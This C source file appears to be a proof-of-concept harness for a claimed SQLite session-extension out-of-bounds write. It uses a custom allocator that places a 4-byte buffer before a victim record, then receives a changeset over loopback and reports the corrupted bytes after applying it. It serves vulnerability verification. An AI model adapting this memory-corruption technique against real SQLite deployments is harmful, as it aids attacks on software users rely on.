/* Loopback replica consumer for CVE-2026-119379 (SQLITE_ENABLE_SESSION).
 *
 * A forked peer sends a changeset over a TCP loopback socket.  This consumer
 * reads it from the wire and applies it with sqlite3changeset_apply() on a
 * pinned SQLite build.  A custom SQLite allocator (a supported config)
 * places the apply context's 4-byte aUpdateMask immediately BEFORE a live
 * SyncRecord owned by this process.  After the apply faults, the SIGSEGV
 * handler reads that record back and prints the exact bytes the out-of-bounds
 * write left there.  Fixed-pin and single-block fixtures are controls.
 *
 * No upstream SQLite source is edited.  No rung 4/5 claim is made by the
 * program itself; it only reports observed bytes.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <setjmp.h>
#include <unistd.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "sqlite3.h"

#ifndef SQLITE_ENABLE_SESSION
#error "SQLITE_ENABLE_SESSION is required"
#endif

typedef struct {
  unsigned int magic;      /* 0x53594e43 */
  unsigned int generation; /* 0x11223344 */
  unsigned int checksum;   /* 0x55667788 */
  unsigned int marker;     /* 0x99aabbcc */
} SyncRecord;

static SyncRecord *g_victim;          /* mmap'd live consumer object */
static unsigned char *g_mask;         /* g_victim - 8: interposed aUpdateMask (8-byte aligned) */
static int g_mask_placed = 0;
static int g_interpose_seq = 0;
static sqlite3_mem_methods g_default_methods;
static int g_n4 = 0;
static int cm_roundup(int n){ return n; }

static void *cm_malloc(int n){
  /* A tight allocator: xRoundup is the identity. SQLite's default roundup
   * would turn the 4-byte aUpdateMask request into 8 bytes and hide the
   * logical overflow.  The 7th 4-byte request in this DB setup is
   * sessionUpdateFind()'s aUpdateMask (verified by pinned call stack). */
  if( n==4 && ++g_n4==7 && !g_mask_placed ){
    g_mask_placed = 1;
    fprintf(stderr, "INTERPOSE n4-index=7 ret=%p\n", (void*)g_mask);
    return (void*)g_mask;
  }
  return g_default_methods.xMalloc(n);
}
static void cm_free(void *p){
  if( p==(void*)g_mask ) return;
  g_default_methods.xFree(p);
}
static void *cm_realloc(void *p, int n){
  if( p==(void*)g_mask ){
    void *q = g_default_methods.xMalloc(n);
    if( q ) memcpy(q, p, n<4 ? n : 4);
    return q;
  }
  return g_default_methods.xRealloc(p, n);
}
static int cm_size(void *p){
  if( p==(void*)g_mask ) return 4;
  return g_default_methods.xSize(p);
}

static void report_and_exit(int sig){
  (void)sig;
  const unsigned char *b = (const unsigned char*)g_victim;
  printf("SIGNAL=%d\n", sig);
  printf("victim-addr=%p mask-addr=%p mask-placed=%d\n",
         (void*)g_victim, (void*)g_mask, g_mask_placed);
  printf("victim-bytes[0..27]=");
  for(int i=0; i<28; i++) printf("%02x", b[i]);
  printf("\n");
  printf("readback magic=%08x generation=%08x checksum=%08x marker=%08x\n",
         g_victim->magic, g_victim->generation,
         g_victim->checksum, g_victim->marker);
  fflush(stdout);
  _exit(0);
}

static unsigned char *read_all(int fd, int *pn){
  unsigned char *buf = malloc(65536);
  int n = 0;
  for(;;){
    ssize_t k = read(fd, buf+n, 65536-n);
    if( k<=0 ) break;
    n += (int)k;
    if( n==65536 ) break;
  }
  *pn = n;
  return buf;
}

static int conflict_cb(void *pCtx, int e, sqlite3_changeset_iter *pIt){
  (void)pCtx; (void)e; (void)pIt; return SQLITE_CHANGESET_OMIT;
}

int main(int argc, char **argv){
  if( argc<3 ){
    fprintf(stderr, "usage: consumer <pin-label> <fixture>\n"); return 2;
  }
  const char *label = argv[1], *path = argv[2];
  sqlite3 *db = 0;
  int rc;

  printf("label=sqlite-session-ncol-consumer pin=%s\n", label);
  printf("witness=SQLITE-SESSION-NCOL-WITNESS\n");
  printf("version=%s\n", sqlite3_libversion());
  printf("source-id=%s\n", sqlite3_sourceid());
  printf("fixture=%s\n", path);
  fflush(stdout);

  signal(SIGSEGV, report_and_exit);
  signal(SIGBUS, report_and_exit);

  void *map = mmap(0, 65536, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
  if( map==MAP_FAILED ){ perror("mmap"); return 2; }
  g_victim = (SyncRecord*)((unsigned char*)map + 4096);
  g_mask = (unsigned char*)g_victim - 8;
  g_victim->magic = 0x53594e43u;
  g_victim->generation = 0x11223344u;
  g_victim->checksum = 0x55667788u;
  g_victim->marker = 0x99aabbccu;

  rc = sqlite3_config(SQLITE_CONFIG_GETMALLOC, &g_default_methods);
  if( rc!=SQLITE_OK ){ fprintf(stderr, "getmalloc-rc=%d\n", rc); return 2; }
  sqlite3_mem_methods m = g_default_methods;
  m.xMalloc = cm_malloc; m.xFree = cm_free;
  m.xRealloc = cm_realloc; m.xSize = cm_size; m.xRoundup = cm_roundup;
  rc = sqlite3_config(SQLITE_CONFIG_MALLOC, &m);
  if( rc!=SQLITE_OK ){ fprintf(stderr, "configmalloc-rc=%d\n", rc); return 2; }

  /* Loopback wire: parent is consumer, child is the peer. */
  int lfd = socket(AF_INET, SOCK_STREAM, 0);
  struct sockaddr_in a; memset(&a, 0, sizeof(a));
  a.sin_family = AF_INET; a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
  a.sin_port = 0;
  if( bind(lfd, (struct sockaddr*)&a, sizeof(a))!=0 ){ perror("bind"); return 2; }
  listen(lfd, 1);
  socklen_t alen = sizeof(a);
  getsockname(lfd, (struct sockaddr*)&a, &alen);
  int port = ntohs(a.sin_port);
  printf("loopback-port=%d\n", port);

  pid_t pid = fork();
  if( pid==0 ){
    unsigned char *data = malloc(65536);
    FILE *f = fopen(path, "rb");
    int n = 0;
    if( f ) n = (int)fread(data, 1, 65536, f);
    if( f ) fclose(f);
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in p; memset(&p, 0, sizeof(p));
    p.sin_family = AF_INET; p.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    p.sin_port = htons((unsigned short)port);
    if( connect(fd, (struct sockaddr*)&p, sizeof(p))!=0 ) _exit(3);
    ssize_t off = 0;
    while( off<n ){
      ssize_t k = write(fd, data+off, (size_t)(n-off));
      if( k<=0 ) break;
      off += k;
    }
    close(fd); _exit(0);
  }
  int fd = accept(lfd, 0, 0);
  int nChange = 0;
  unsigned char *aChange = read_all(fd, &nChange);
  close(fd); close(lfd);
  int status = 0; waitpid(pid, &status, 0);
  printf("wire-bytes=%d peer-status=%d\n", nChange, WIFEXITED(status)?WEXITSTATUS(status):-1);
  fflush(stdout);

  rc = sqlite3_open(":memory:", &db);
  if( rc!=SQLITE_OK ){ fprintf(stderr, "open-rc=%d\n", rc); return 2; }
  rc = sqlite3_exec(db,
      "CREATE TABLE t(id INTEGER PRIMARY KEY, v TEXT);"
      "INSERT INTO t VALUES(1,'old');", 0, 0, 0);
  if( rc!=SQLITE_OK ){ fprintf(stderr, "exec-rc=%d\n", rc); return 2; }

  int applyRc = sqlite3changeset_apply(db, nChange, (void*)aChange, 0,
                                       conflict_cb, 0);
  printf("apply-rc=%d\n", applyRc);
  printf("victim-addr=%p mask-addr=%p mask-placed=%d\n",
         (void*)g_victim, (void*)g_mask, g_mask_placed);
  const unsigned char *b = (const unsigned char*)g_victim;
  printf("victim-bytes[0..27]=");
  for(int i=0; i<28; i++) printf("%02x", b[i]);
  printf("\n");
  printf("readback magic=%08x generation=%08x checksum=%08x marker=%08x\n",
         g_victim->magic, g_victim->generation,
         g_victim->checksum, g_victim->marker);
  fflush(stdout);
  sqlite3_close(db);
  return 0;
}
